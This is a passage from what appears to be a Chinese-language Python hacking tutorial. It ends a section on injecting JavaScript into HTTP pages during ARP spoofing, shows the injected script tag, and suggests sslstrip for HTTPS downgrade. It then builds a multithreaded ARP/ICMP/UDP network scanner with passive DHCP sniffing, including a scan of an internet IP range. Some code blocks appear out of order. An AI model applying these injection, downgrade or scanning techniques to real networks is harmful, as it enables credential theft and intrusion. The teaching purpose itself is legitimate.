![](img/34289ac1ca48c20ab28889d99565e5a4_464_0.png)

如果你查看页面源代码，也会看到注入的代码：

```javascript
<script>
document.getElementById("randomToilet").onclick = function() {
  var randStr = Array(5|1).join((Math.random().toString(36)+'000000000000000000').slice(2, 18)).slice(0, 5);
  var timestr = Math.round((new Date()).getTime() / 1000);
  var final = randStr + "-" + timestr;
  location.href = "/" + final;
}
</script>
    <div>
      <div>
    </div>
    <div>
      <div>
    </div>
    <script>alert('Javascript 注入成功！');</script></body>
</html>
```

太棒了！现在你的操作不再受限于此了！你可以注入 HTML 和 CSS，替换标题、样式、图片以及更多内容；唯一的限制是你的想象力。真正的黑客可以注入恶意的 JavaScript 代码来窃取你的凭证以及使用许多其他技术。当你完成攻击后，别忘了停止脚本以及 ARP 欺骗。

请注意，该代码仅在 HTTP 网站上有效，就像在嗅探 HTTP 数据包部分所述。如果你想让它在 HTTPS 上工作，可以考虑使用像 [sslstrip](sslstrip) 这样的工具将目标机器从 HTTPS 降级为 HTTP，尽管它并非对所有 HTTPS 站点都有效。

### 高级网络扫描器

在本节中，我们将扩展本章开头构建的网络扫描器，以添加以下功能：

-   **检测当前网络**：自动检测用户连接到的网关、子网和子网掩码。
-   **被动扫描**：被动嗅探网络中的数据包，并将任何新检测到的设备添加到我们的列表中。
-   **在线 IP 扫描**：能够对任何在线 IP 地址范围进行 IP 扫描。
-   **UDP 和 ICMP 扫描**：除了我们使用的 ARP 扫描外，高级网络扫描器还具有 UDP 和 ICMP 扫描，以增加更多的健壮性，因为某些设备可能不会响应 ARP 数据包。
-   **DHCP 监听器**：当设备通过 DHCP 数据包连接到网络时，添加其主机名。

值得注意的是，你将能够在任何平台上运行高级网络扫描器，包括 Windows。我已在 Windows 10 和 Kali Linux 上进行了测试，它在两种环境下都运行良好。

我们将广泛使用 threading 模块；嗅探器应该在一个单独的线程中运行，UDP 和 ICMP 扫描器以及 DHCP 监听器也是如此。

除此之外，你还有机会学习 Python 内置标准库中提供的一个便捷模块，即 `ipaddress`。`ipaddress` 模块提供了轻松操作和生成 IP 地址的功能；我将在讲解过程中进行说明。

除了 Scapy 库之外，我们还需要安装 pandas 以便轻松打印和处理网络设备数据：
`$ pip install pandas`

该程序的代码是最长的，有超过 500 行代码，使用了六个模块。要开始，请打开一个新的 Python 文件，命名为 `advanced_network_scanner.py`，并导入必要的库：

```python
from scapy.all import *
import ipaddress
import threading
import time
import pandas as pd
import logging
log = logging.getLogger("scapy.runtime")
log.setLevel(logging.ERROR)  # 移除 scapy 警告
```

由于我们将使用线程，因此我们需要一个锁来确保一次只有一个线程打印：

```python
# 打印锁，避免打印重叠
print_lock = threading.Lock()
# 每个线程扫描的 IP 地址块大小
NUM_IPS_PER_CHUNK = 10
```

每当一个线程想要向控制台打印时，都会获取 `print_lock`，这样我们就可以避免线程同时打印造成的输出重叠。当 Python 中的 `with` 语句获取一个锁时，其他线程所有尝试获取该锁的操作都会被阻塞，直到锁被释放（退出 `with` 语块）。

`NUM_IPS_PER_CHUNK` 常量是 ICMP 和 UDP 扫描器使用的每个线程扫描的 IP 地址数量，这个数字越小，生成的线程就越多，因此扫描速度就越快。

### 实现扫描功能

接下来，让我们定义用于扫描网络的三个主要函数，从我们的 ARP 扫描器开始，它类似于本章前面简单网络扫描器中的做法：

```python
# 一个用于 ARP 扫描网络或单个 IP 的函数
def get_connected_devices_arp(ip, timeout=3):
    # 创建一个列表来存储已连接的设备
    connected_devices = []
    # 创建一个 ARP 请求
    arp_request = Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip)
    # 发送数据包并接收响应
    answered_list = srp(arp_request, timeout=timeout, verbose=False)[0]
    # 解析响应
    for element in answered_list:
        # 创建一个字典来存储 IP 和 MAC 地址
        # 并将其添加到列表中
        connected_devices.append({"ip": element[1].psrc, "mac": element[1].hwsrc, "hostname": None, "vendor_id": None})
    # 返回已连接设备列表
    return connected_devices
```

就像我们之前所做的，我们向所有设备发送一个 ARP 请求并等待 ARP 回复。

接下来，让我们创建一个用于发送 ICMP 回显的函数：

```python
# 一个通过 ICMP 扫描网络的函数
def get_connected_devices_icmp(ip, timeout=3):
    # with print_lock:
    #    print(f"[*] 正在使用 ICMP 扫描 {ip}")
```# 创建一个列表来存储已连接的设备
connected_devices = []

# 创建一个ICMP数据包
icmp_packet = IP(dst=ip)/ICMP()

# 发送数据包并接收响应
response = sr1(icmp_packet, timeout=timeout, verbose=False)

# 检查响应是否不为空
if response is not None:
    # 创建一个字典来存储IP和MAC地址
    # with print_lock:
    #     print(f'[*] ICMP response from {response.src}')
    # 将设备添加到列表中
    connected_devices.append({"ip": response.src, "mac": None, "hostname": None, "vendor_id": None})

# 返回已连接设备的列表
return connected_devices

此函数接收参数中的IP地址，并返回一个已连接设备的列表。当然，如果该IP是活动的，则只会返回一个IP地址，否则返回一个空列表。以上代码精确地实现了`ping`命令的功能，但它是使用Scapy以编程方式实现的。接下来，是负责通过UDP扫描IP地址的函数：

# 一个通过UDP扫描网络的函数
def get_connected_devices_udp(ip, timeout=3):
    # with print_lock:
    #     print(f"[*] Scanning {ip} using UDP")
    # 创建一个列表来存储已连接的设备
    connected_devices = []

    # 创建一个UDP数据包
    udp_packet = IP(dst=ip)/UDP(dport=0)
    # 发送数据包并接收响应
    response = sr1(udp_packet, timeout=timeout, verbose=False)
    # 检查响应是否不为空
    if response is not None:
        # 创建一个字典来存储IP和MAC地址
        # with print_lock:
        #     print(f"[*] UDP response from {response.src}")
        # 将新设备添加到列表中
        connected_devices.append({"ip": response.src, "mac": None, "hostname": None, "vendor_id": None})

    # 返回已连接设备的列表
    return connected_devices

上述函数使用UDP协议对关闭的端口进行ping操作（端口0最可能是关闭的端口），这会从活动的主机产生ICMP端口不可达错误，正如[Scapy文档](Scapy documentation)中演示的那样。

### 编写工具函数

接下来，我们需要为我们的网络扫描器定义许多工具函数；有些函数很平凡但很有必要。让我们从一个向网络中发送ARP请求以获取特定IP地址的MAC地址的函数开始：

def get_mac(ip, timeout=3):
    """返回设备的MAC地址"""
    connected_device = get_connected_devices_arp(ip, timeout)
    # 检查已连接设备列表是否不为空
    if connected_device:
        try:
            # 返回mac地址
            return connected_device[0]["mac"]
        except (IndexError, KeyError):
            # 如果没有收到响应，则返回None
            return None

我们使用之前定义的`get_connected_devices_arp()`函数来获取已连接的设备，并从中提取MAC地址。

接下来，让我们创建一个函数，将一个子网（使用CIDR表示法）转换为该子网下的IP地址列表：

# 一个从子网获取IP地址列表的函数
def get_ip_subnet(subnet):
    # 创建一个列表来存储ip地址
    ip_subnet = []
    # 遍历子网中的ip地址
    for ip_int in ipaddress.IPv4Network(subnet):
        # 将ip地址添加到列表中
        ip_subnet.append(str(ip_int))
    # 返回ip地址列表
    return ip_subnet

我们将在ICMP和UDP扫描器中使用此函数，这样IP地址就可以分配到我们将要启动的线程中。这是我们第一次使用`ipaddress`模块。这里，我们使用`IPv4Network()`类来表示一个32位的IPv4网络。它将子网作为地址接受。例如，192.168.1.0/24就是这个类可以接受的子网。`IPv4Network()`的酷之处在于我们可以遍历它并提取该子网下的所有IP地址。以我们的示例来说，192.168.1.0/24将返回从192.168.1.0到192.168.1.255的所有IP地址；我们将它们存储在`ip_subnet`列表中然后返回。

我们的下一个工具函数是一个提取关于我们网络设置信息的函数：网关IP、子网和网络的子网掩码：

# 一个获取网关、子网和子网掩码的函数
def get_gateway_subnet_netmask(iface):
    """返回网关、子网和子网掩码"""
    # 根据操作系统获取接口名称
    iface_name = iface.network_name if os.name == "nt" else iface
    # 获取该接口的路由
    routes = [route for route in conf.route.routes if route[3] == iface_name]
    subnet, gateway, netmask = None, None, None
    # 遍历路由
    for route in routes:
        if route[2] != "0.0.0.0":
            gateway = route[2]
        elif str(ipaddress.IPv4Address(route[0])).endswith(".0"):
            subnet = str(ipaddress.IPv4Address(route[0]))
            netmask = str(ipaddress.IPv4Address(route[1]))
            break
    return gateway, subnet, netmask

此函数为给定的接口名称提取上述信息，因此如果你的网卡连接到特定网络，它会使用Scapy获取网关IP、子网和网络掩码。当用户未指定时，我们将使用此作为默认扫描子网。

Scapy中的网络掩码采用点分十进制格式（如255.255.255.0），我们需要一种方法将其转换为CIDR表示法（例如/24），以便我们可以使用上面的`get_ip_subnet()`来获取IP地址。因此，下面的函数将点分十进制子网掩码转换为二进制，并计算其中1的数量，从而得到CIDR格式的子网掩码：

# 一个将子网掩码从点分十进制转换为CIDR的函数
def netmask_to_cidr(netmask):
    """将子网掩码从点分十进制转换为CIDR"""
    binary_str = ""
    for octet in netmask.split("."):
        # 将八位字节转换为二进制
        binary_str += bin(int(octet))[2:].zfill(8)
    # 返回二进制字符串中1的数量
    return str(len(binary_str.rstrip("0")))

接下来，我定义三个用于验证IP地址的函数，第一个用于验证子网：

def is_valid_subnet_cidr(subnet_cidr):
    """判断一个字符串是否是有效的/地址"""
    try:
        # 分割子网和cidr
        subnet, cidr = subnet_cidr.split("/")
        # 检查cidr是否有效
        if not 0 <= int(cidr) <= 32:
            return False
        # 检查子网是否有效
        ipaddress.IPv4Network(subnet_cidr)  # 如果无效则抛出ValueError
        # 如果子网和cidr都有效，则返回True
        return True
    except ValueError:
        # 如果子网和cidr无效，则返回False
        return False

上述函数在子网采用CIDR表示法时返回True，否则返回False。
其次，一个验证IP地址范围的函数：

# 一个验证ip地址范围的函数
def is_valid_ip_range(ip_range):
    """判断一个字符串是否是有效的- IP地址范围"""
    try:
        # 分割起始和结束ip地址
        start, end = ip_range.split("-")
        # 检查起始和结束ip地址是否有效
        if not is_valid_ip(start) or not is_valid_ip(end):
            return False
        # 如果起始和结束ip地址都有效，则返回True
        return True
    except ValueError:
        # 如果起始和结束ip地址无效，则返回False
        return False

由于我们允许用户（他们不太了解CIDR表示法）指定要扫描的IP地址范围，我们使用上述函数来判断IP范围是否有效。第三，`is_valid_ip_range()`使用`is_valid_ip()`函数来验证单个IP地址，其实现如下：

def is_valid_ip(ip):
    """判断一个字符串是否是有效的IP地址"""
    try:
        # 检查ip地址是否有效
        ipaddress.ip_address(ip)
        # 如果ip地址有效，则返回True
        return True
    except ValueError:
        # 如果ip地址无效，则返回False
        return False

`ip_address()`函数在IP地址无效时会引发`ValueError`，这就是我们判断一段文本是否为IP地址的依据。最后，到目前为止我们见过的所有工具函数中最有用的一个；将IP范围转换为子网：

def ip_range_to_subnets(ip_range):"""一个将IP地址范围转换为子网列表的函数，假设该范围是有效的"""

# 分割起始和结束IP地址

start_ip, end_ip = ip_range.split("-")

# 返回子网列表

return [str(ip) for ip in ipaddress.summarize_address_range(ipaddress.IPv4Address(start_ip), ipaddress.IPv4Address(end_ip))]

上述函数接受一个IP地址范围（例如192.168.1.1-192.168.1.255），并将其转换为子网列表，以便后续供扫描器使用；它使用了便捷的`summarize_address_range()`函数来完成此操作。

### 创建扫描器类

现在我们已经编写了所有实用函数，让我们开始编写扫描器。首先是ARPScanner类：

```python
class ARPScanner(threading.Thread):

    def __init__(self, subnets, timeout=3, interval=60):
        super().__init__()
        self.subnets = subnets
        self.timeout = timeout
        self.interval = interval
        # 为线程设置一个名称
        self.name = f"ARPScanner-{subnets}-{timeout}-{interval}"
        self.connected_devices = []
        self.lock = threading.Lock()

    def run(self):
        try:
            while True:
                for subnet in self.subnets:
                    connected_devices = get_connected_devices_arp(subnet, self.timeout)
                    with self.lock:
                        self.connected_devices += connected_devices
                # with print_lock:
                #     print(f"[+] Got {len(self.connected_devices)} devices from {self.subnets} using ARP")
                time.sleep(self.interval)
        except KeyboardInterrupt:
            print(f"[-] Stopping {self.name}")
            return
```

这个类（以及即将出现的其他类）扩展了`threading`模块中的`Thread`类，表明它不会在主线程中运行，而是在一个单独的线程中运行。该类接收子网列表、以秒为单位的超时时间以及间隔（同样以秒为单位），该间隔指示下一次扫描何时执行。当我们从类外部调用`.start()`时，`run()`函数会在底层被调用。在ARPScanner的`run()`方法中，我们遍历子网列表，扫描每个子网中的连接设备（使用我们之前定义的`get_connected_devices_arp()`函数），并将它们添加到我们的`connected_devices`列表中。我们通过一个while循环持续运行此操作，并在完成后休眠`self.interval`秒。当然，你可能会想这段代码是否永远不会停止，是的，你是对的。然而，生成ARP扫描器的线程将是一个守护线程，这意味着它会在主线程结束时结束（例如，当我们点击CTRL+C时）。接下来，我们的ICMP和UDP扫描器的大部分代码是相同的。因此，我编写了一个包含两者共同点的父类：

```python
# 抽象扫描器类
class Scanner(threading.Thread):

    def __init__(self, subnets, timeout=3, interval=60):
        super().__init__()
        self.subnets = subnets
        self.timeout = timeout
        self.interval = interval
        self.connected_devices = []
        self.lock = threading.Lock()

    def get_connected_devices(self, ip_address):
        # 此方法应在子类中实现
        raise NotImplementedError("This method should be implemented in UDPScanner or ICMPScanner")

    def run(self):
        while True:
            for subnet in self.subnets:
                # 从子网获取IP地址
                ip_addresses = get_ip_subnet(subnet)
                # 将IP地址分成块以进行多线程处理
                ip_addresses_chunks = [ip_addresses[i:i + NUM_IPS_PER_CHUNK] for i in range(0, len(ip_addresses), NUM_IPS_PER_CHUNK)]
                # 创建一个列表来存储线程
                threads = []
                # 遍历IP地址块
                for ip_addresses_chunk in ip_addresses_chunks:
                    # 创建一个线程
                    thread = threading.Thread(target=self.scan, args=(ip_addresses_chunk,))
                    # 将线程添加到列表中
                    threads.append(thread)
                    # 启动线程
                    thread.start()
                # 遍历线程
                for thread in threads:
                    # 等待线程完成，也许这个循环应该被删除，因为其他子网正在等待
                    # （如果有多个子网）
                    thread.join()
            time.sleep(self.interval)

    def scan(self, ip_addresses):
        for ip_address in ip_addresses:
            connected_devices = self.get_connected_devices(ip_address)
            with self.lock:
                self.connected_devices += connected_devices
```

UDP和ICMP扫描器的主要区别在于`get_connected_devices()`方法。因此，在父类中，我抛出一个`NotImplementedError`来表明这个类不应该被实例化。
`run()`方法与ARP扫描器非常相似。然而，我们使用我们的`get_ip_subnet()`实用函数来获取要扫描的IP地址列表；然后我们将这些IP地址分成块，以生成多个线程来扫描它们。我们同样休眠`self.interval`秒，然后重复此操作。
`scan()`方法遍历IP地址，并通过调用`self.get_connected_devices()`方法（稍后由ICMP和UDP扫描器类实现）来扫描每个IP。之后，它将连接的设备添加到`self.connected_devices`属性中。

接下来，让我们编写ICMPScanner()和UDPScanner()类：

```python
class ICMPScanner(Scanner):

    def __init__(self, subnets, timeout=3, interval=60):
        super().__init__(subnets, timeout, interval)
        # 为线程设置一个名称
        self.name = f"ICMPScanner-{subnets}-{timeout}-{interval}"

    def get_connected_devices(self, ip_address):
        return get_connected_devices_icmp(ip_address, self.timeout)

class UDPScanner(Scanner):

    def __init__(self, subnets, timeout=3, interval=60):
        super().__init__(subnets, timeout, interval)
        # 为线程设置一个名称
        self.name = f"UDPScanner-{subnets}-{timeout}-{interval}"

    def get_connected_devices(self, ip_address):
        return get_connected_devices_udp(ip_address, self.timeout)
```

我们只是为线程添加了一个名称，并重写了`get_connected_devices()`方法。每个类都使用其自己的扫描函数。
除了ARP、UDP和ICMP扫描器之外，被动监控是发现连接设备的另一种有用方式。换句话说，持续嗅探网络中的数据包，并搜索正在网络中通信的设备。
因此，另一个用于被动监控的类：

```python
class PassiveSniffer(threading.Thread):

    def __init__(self, subnets):
        super().__init__()
        self.subnets = subnets
        self.connected_devices = []
        self.lock = threading.Lock()
        self.networks = [ipaddress.IPv4Network(subnet) for subnet in self.subnets]
        # 添加停止事件
        self.stop_sniff = threading.Event()

    def run(self):
        sniff(
            prn=self.process_packet,  # 处理数据包的函数
            store=0,  # 不在内存中存储数据包
            stop_filter=self.stop_sniffer,  # 当stop_sniff被设置时停止嗅探
        )

    def process_packet(self, packet):
        # 检查数据包是否有IP层
        if packet.haslayer(IP):
            # 获取源IP地址
            src_ip = packet[IP].src
            # 检查源IP地址是否在子网中
            if self.is_ip_in_network(src_ip):
                # 获取MAC地址
                src_mac = packet[Ether].src
                # 创建一个字典来存储设备信息
                device = {"ip": src_ip, "mac": src_mac, "hostname": None, "vendor_id": None}
                # 将设备添加到列表中
                if device not in self.connected_devices:
                    with self.lock:
                        self.connected_devices.append(device)
                # with print_lock:
                #     print(f"[+] Found {src_ip} using passive sniffing")
        # 查找DHCP数据包
        if packet.haslayer(DHCP):
            # 首先将这些变量初始化为None
            target_mac, requested_ip, hostname, vendor_id = [None] * 4
            # 获取请求者的MAC地址
            if packet.haslayer(Ether):
```

### 编写主代码

最后，是 `main()` 函数：

```python
def main(args):
    if not args.network:
        # get gsn
        _, subnet, netmask = get_gateway_subnet_netmask(conf.iface)
        # get the cidr
        cidr = netmask_to_cidr(netmask)
        subnets = [f"{subnet}/{cidr}"]
    else:
        # check if the network passed is a valid / format
        if is_valid_subnet_cidr(args.network):
            subnets = [args.network]
        elif is_valid_ip_range(args.network):
            # convert the ip range to a subnet
            subnets = ip_range_to_subnets(args.network)
            print(f"[+] Converted {args.network} to {subnets}")
        else:
            print(f"[-] Invalid network: {args.network}")

        # get gsn
        _, subnet, netmask = get_gateway_subnet_netmask(conf.iface)
        # get the cidr
        cidr = netmask_to_cidr(netmask)
```

这个类比较特殊；它不会在网络上发送任何数据包，只是监听它们。

`process_packet()` 方法会寻找 IP 数据包，并检查该数据包的源 IP 是否在我们尝试扫描的网络中（使用 `self.is_ip_in_network()` 方法进行判断）。如果是，我们便将其添加到 `self.connected_devices` 中。这里还有一个 DHCP 监听功能。在 `process_packet()` 方法的第二个 `if` 语句中，我们寻找包含有关尝试连接网络的设备信息的 DHCP 数据包。如果成功捕获，我们将信息添加到我们的 `self.connected_devices` 列表属性中。这个类不会是守护线程。因此，必须调用 `join()` 方法来停止嗅探器。我们借助 `threading.Event()` 来实现这一点；我们将其传递给 `sniff()` 函数中的 `stop_filter` 属性。如果事件被设置（通过调用 `.set()` 方法），`is_set()` 函数将返回 `False`，从而停止嗅探；这是在不强制中断的情况下停止嗅探的好方法。对于我们的最后一个类，我们需要一个类，将我们已定义的所有扫描器组合成一个类，这样我们只需调用一次，它就能根据传递的参数为我们进行扫描：

```python
# an aggregator class between scanners
class NetworkScanner(threading.Thread):
    def __init__(self, subnets, timeout=3, **kwargs):
        super().__init__()
        self.subnets = subnets
        self.timeout = timeout
        self.daemon = True
        self.connected_devices = pd.DataFrame(columns=["ip", "mac"])
        self.arpscanner_interval = kwargs.get("arpscanner_interval", 60)
        self.udpscanner_interval = kwargs.get("udpscanner_interval", 60)
        self.icmpscanner_interval = kwargs.get("icmpscanner_interval", 60)
        self.interval = kwargs.get("interval", 5)
        self.lock = threading.Lock()
        # create a list to store the threads
        self.threads = []

    def run(self):
        # create a dataframe to store the connected devices
        connected_devices = pd.DataFrame(columns=["ip", "mac"])
        # create a thread for the ARP scanner
        if self.arpscanner_interval:
            thread = ARPScanner(self.subnets, self.timeout, self.arpscanner_interval)
            self.threads.append(thread)
            thread.start()
        # create a thread for the UDP scanner
        if self.udpscanner_interval:
            thread = UDPScanner(self.subnets, self.timeout, self.udpscanner_interval)
            self.threads.append(thread)
            thread.start()
        # create a thread for the ICMP scanner
        if self.icmpscanner_interval:
            thread = ICMPScanner(self.subnets, self.timeout, self.icmpscanner_interval)
            self.threads.append(thread)
            thread.start()

        while True:
            # loop through the threads
            for thread in self.threads:
                # add the connected devices to the dataframe
                with thread.lock:
                    connected_devices = pd.concat([connected_devices, pd.DataFrame(thread.connected_devices)])
            # get the MAC addresses when the MAC is None
            try:
                connected_devices["mac"] = connected_devices.apply(
                    lambda x: get_mac(x["ip"]) if x["mac"] is None else x["mac"], axis=1
                )
            except ValueError:
                pass  # most likely the dataframe is empty
            # set the connected devices
            with self.lock:
                self.connected_devices = pd.concat([self.connected_devices, connected_devices])
            time.sleep(self.interval)
```

这个类接受扫描器的间隔秒数。如果间隔为 0，则该扫描器根本不会运行。在 `run()` 方法中，我们调用扫描器并将连接的设备连接在一起；我们甚至使用我们的 `get_mac()` 函数来获取没有 MAC 地址的 IP 地址的 MAC 地址（在 ICMP 和 UDP 扫描器中会出现这种情况）。

当然，你可能会说许多 IP 地址会重复，因为所有扫描器都是单独运行的，并且到目前为止没有通信方式。这个高级网络扫描器的强大之处在于，如果一个扫描器没有检测到设备，另一个扫描器会检测到。因此，为了能够合并 IP 地址，下面的函数负责这项工作：

```python
# a function to aggregate the connected devices from the NetworkScanner class and the PassiveSniffer
def aggregate_connected_devices(previous_connected_devices, network_scanner, passive_sniffer):
    # get the connected devices from the network scanner
    with network_scanner.lock:
        connected_devices = network_scanner.connected_devices
    # get the connected devices from the passive sniffer
    if passive_sniffer:
        with passive_sniffer.lock:
            passive_devices = passive_sniffer.connected_devices
    else:
        # create an empty list
        passive_devices = []
    # combine the connected devices from the previous scan, the network scanner, and the passive sniffer
    connected_devices = pd.concat([
        previous_connected_devices,
        connected_devices,
        pd.DataFrame(passive_devices, columns=["ip", "mac", "hostname", "vendor_id"])  # convert the list to a dataframe
    ])
    # remove duplicate ip addresses with least info
    connected_devices = connected_devices.sort_values(["mac", "hostname", "vendor_id"], ascending=False).drop_duplicates("ip", keep="first")
    # connected_devices.drop_duplicates(subset="ip", inplace=True)
    # drop the rows with None IP Addresses
    connected_devices.dropna(subset=["ip"], inplace=True)
    # sort the connected devices by ip & reset the index
    connected_devices = connected_devices.sort_values(by="ip")
    connected_devices = connected_devices.reset_index(drop=True)
    return connected_devices
```

聚合函数接收之前连接的设备、`NetworkScanner()` 和 `PassiveSniffer()` 实例，并将所有连接的设备合并为一个准备就绪的数据框。连接之后，我们删除具有最少信息的重复 IP 地址（某些 IP 地址使用我们的 DHCP 监听器会附带 MAC、主机名和供应商 ID，因此我们需要保留这些信息），并在返回前对其进行排序。

```python
target_mac = packet.getlayer(Ether).src
# get the DHCP options
dhcp_options = packet[DHCP].options
for item in dhcp_options:
    try:
        label, value = item
    except ValueError:
        continue
    if label == "requested_addr":
        requested_ip = value
    elif label == "hostname":
        # get the hostname of the device
        hostname = value.decode()
    elif label == "vendor_class_id":
        # get the vendor ID
        vendor_id = value.decode()
        # create a dictionary to store the device info
        device = {"ip": requested_ip, "mac": target_mac, "hostname": hostname, "vendor_id": vendor_id}
        with print_lock:
            print(f"[+] Found {requested_ip} using DHCP: {device}")
        # add the device to the list
        if device not in self.connected_devices:
            with self.lock:
                self.connected_devices.append(device)

    def is_ip_in_network(self, ip):
        # check if the ip address is in the subnet
        for network in self.networks:
            if ipaddress.IPv4Address(ip) in network:
                return True
        return False

    def join(self):
        # set the stop sniff event
        self.stop_sniff.set()
        # join the thread
        super().join()

    def stop_sniffer(self, packet):
        return self.stop_sniff.is_set()
```

### 运行程序

太好了！我们终于完成了！现在让我们来运行程序。
无需指定，所有扫描器都会自动运行。
在不传递任何参数的情况下启动脚本：

```
$ python advanced_network_scanner.py
```

程序将开始运行并持续扫描存活的IP地址，直到你按下 CTRL+C 退出为止。
默认情况下，ARP、ICMP和UDP扫描器是启用的，且每60秒运行一次；你可以为每个扫描器更改间隔时间：

```
$ python advanced_network_scanner.py -a 30 -u 120 -p 120
```

以下执行将每30秒运行一次ARP扫描器，每两分钟运行一次UDP和ICMP扫描器。
有些设备可能距离扫描器较远，导致数据包回传时出现延迟。因此，超时（timeout）参数允许你对此进行调整。你可以增加它以等待更长时间，或减少它以缩短等待。默认情况下，超时参数是3秒；让我们将其更改为1秒以实现更快的扫描：

```
$ python advanced_network_scanner.py -t 1
```

你也可以使用该程序扫描你选择的私有网络。如果你的设备连接到多个网络（通过多个网卡），你可以：

```
$ python advanced_network_scanner.py -n 192.168.43.0/24
```

这将扫描192.168.43.0/24子网。你也可以用它来扫描互联网上的IP范围（扫描谷歌的一个IP范围）：

```
$ python advanced_network_scanner.py -n 216.58.192.0-216.58.223.255 -a 300 -p 300 -u 300
```

由于IP范围有点大，我已经将扫描器间隔增加到了5分钟。运行它，几分钟后，你将获得该范围内存活IP地址的列表。
回到局域网扫描。被动嗅探器是该脚本的一大优点；让我们添加它：

```
$ python advanced_network_scanner.py --passive
```

现在，结合ARP、UDP、ICMP扫描器和被动嗅探器，检测设备的速度快多了。执行几分钟后，这是我的输出结果：

| 设备 | IP 地址 | MAC 地址 | 主机名 | DHCP 厂商标识 |
|--------|------------|-------------|----------|----------------|
| 1 | 192.168.1.1 | 68::7b:b7::be | None | None |
| 2 | 192.168.1.100 | ca::0a:7e::7d | Abdou-s-A52s | android-dhcp-12 |
| 3 | 192.168.1.101 | b2::9a:04::f4 | None | None |
| 4 | 192.168.1.105 | d8::65:55::49 | DESKTOP-PSU2DCJ | MSFT 5.0 |
| 5 | 192.168.1.107 | c2::47:06::a8 | None | None |
| 6 | 192.168.1.109 | ea::ad:be::ff | DESKTOP-JCAH48A | MSFT 5.0 |
| 7 | 192.168.1.117 | 64::02:07::50 | None | None |
| 8 | 192.168.1.132 | ea::8b:83::e3 | None | None |
| 9 | 192.168.1.166 | 48::7e:b1::4a | None | None |

这太棒了；你可以看到我们的网络扫描器现在更加强大，所有设备都被检测到了（我已经在路由器仪表板中确认过）；有些设备不回复ICMP，UDP扫描器会检测到它们；有些设备不发送ARP回复，ICMP或UDP扫描器会检测到它们。DHCP监听器也按预期工作；程序检测到了三个设备的主机名，因为这三个设备是在我们运行脚本之后才连接到网络的。

我们还仅通过DHCP请求数据包得知，192.168.1.105和192.168.1.109设备是Windows机器，因为它们使用MSFT 5.0作为其DHCP类别厂商标识符。我们还知道192.168.1.100（我的手机）是一部运行Android 12的手机。

首先，`main()`函数会检查是否向脚本传递了网络参数。如果是，我们会检查传递的网络文本是否是有效的子网地址。如果有效，我们创建一个包含一个子网的列表。如果无效，我们检查它是否是一个IP范围，并将其转换为子网。如果未指定网络或指定格式错误，我们将使用`get_gateway_subnet_netmask()`实用函数自动检测默认接口的网络。
其次，如果传递了`passive`参数，我们就启动被动嗅探器。
第三，我们启动网络扫描器并将间隔参数传递给它。之后，我们启动主程序循环，该循环不断从扫描器中提取已连接设备，使用`aggregate_connected_devices()`函数对它们进行聚合，最后打印它们。
如果检测到CTRL+C，我们会通过`KeyboardInterrupt`捕获它，并在被动嗅探器运行时将其停止。

对于最终代码，让我们使用`argparse`模块来解析命令行参数并将其传递给`main()`函数：

```python
if __name__ == "__main__" :

    import argparse

    parser = argparse.ArgumentParser(description="Advanced Network Scanner")

    parser.add_argument("-n", "--network", help="要扫描的网络，格式为 /，例如 192.168.1.0/24。\n或IP地址范围，例如 192.168.1.1-192.168.1.255。如果未指定，将自动检测默认接口的网络")

    parser.add_argument("-t", "--timeout", help="每次扫描的超时时间，默认为3秒", type=float, default=3.0)

    parser.add_argument("-a", "--arp", help="ARP扫描器间隔（秒），默认为60秒", type=int, default=60)

    parser.add_argument("-u", "--udp", help="UDP扫描器间隔（秒），默认为60秒", type=int, default=60)

    parser.add_argument("-p", "--icmp", help="ICMP扫描器间隔（秒），默认为60秒", type=int, default=60)

    parser.add_argument("-i", "--interval", help="打印已连接设备的间隔（秒），默认为5秒", type=int, default=5)

    parser.add_argument("--passive", help="使用被动嗅探", action="store_true")

    # 解析参数
    args = parser.parse_args()

    # 运行程序
    main(args)
```

好的，总共有七个参数可以传递：
- 要扫描的网络，子网或IP范围格式。如前所述，如果未指定，将自动检测网络。
- 每次扫描的超时时间（秒）；默认为3。
- ARP扫描器间隔，默认60秒，意味着ARP扫描器每60秒运行一次。如果设置为0，则禁用ARP扫描器。
- UDP扫描器的行为与ARP扫描器相同。
- ICMP扫描器同上。
- 打印已连接设备的间隔（秒）；默认为5。
- 是否运行被动监控（即，

```python
subnets = [f"{subnet}/{cidr}"]

print(f"[*] 使用默认网络: {subnets}")

# 如果指定了则启动被动嗅探器
if args.passive:
    passive_sniffer = PassiveSniffer(subnets)
    passive_sniffer.start()
else:
    passive_sniffer = None

connected_devices = pd.DataFrame(columns=["ip", "mac"])

# 创建网络扫描器对象
network_scanner = NetworkScanner(subnets, timeout=args.timeout,
                                 arpscanner_interval=args.arp,
                                 udpscanner_interval=args.udp,
                                 icmpscanner_interval=args.icmp,
                                 interval=args.interval)
network_scanner.start()

# 休眠5秒，给用户时间阅读一些日志信息
time.sleep(5)

try:
    while True:
        # 聚合已连接的设备
        connected_devices = aggregate_connected_devices(
            connected_devices, network_scanner, passive_sniffer)

        # 创建已连接设备的副本数据框
        printing_devices_df = connected_devices.copy()

        # 在开头添加从1到n的索引列
        printing_devices_df.insert(0, "index", range(1, len(printing_devices_df) + 1))

        # 重命名列
        printing_devices_df.columns = ["设备", "IP 地址", "MAC 地址", "主机名", "DHCP 厂商标识"]

        # 清屏
        os.system("cls" if os.name == "nt" else "clear")

        # 打印数据框
        if not printing_devices_df.empty:
            with print_lock:
                print(printing_devices_df.to_string(index=False))

        # 休眠几秒
        time.sleep(args.interval)

except KeyboardInterrupt:
    print("[+] 正在停止网络扫描器")
    # 如果被动嗅探器正在运行，则停止它
    if passive_sniffer:
        passive_sniffer.join()
```## 最后的结语与扩展程序的提示

好了！我们的程序就介绍到这里。剩下的段落是为你提供一些提示，以便进一步扩展该程序并为其添加更多功能。

我要求你做的第一个代码修改是，为程序添加传递接口名称的功能。目前，该程序只使用默认网卡。但是，如果你有多个网络接口，可能每次操作都必须指定接口名称。

添加这个功能并不难，因为数据包发送函数（例如 `srp()` 和 `sr1()` 函数）以及 `sniff()` 函数已经具有 `iface` 属性；你只需要在我们创建的类中添加传递参数的部分即可。

请注意，我们没有在扫描器或被动监听部分打印任何消息；你可以取消这些 print 语句的注释以查看程序的工作原理。但是，为了在大型程序中进行更可靠的日志记录，建议使用日志模块（我们已经导入了它）将消息记录到日志文件中，而不是打印到控制台。

你还需要为日志文件记录创建一个单独的锁，因为多个线程可能同时读写，这可能导致数据丢失和文本重叠。

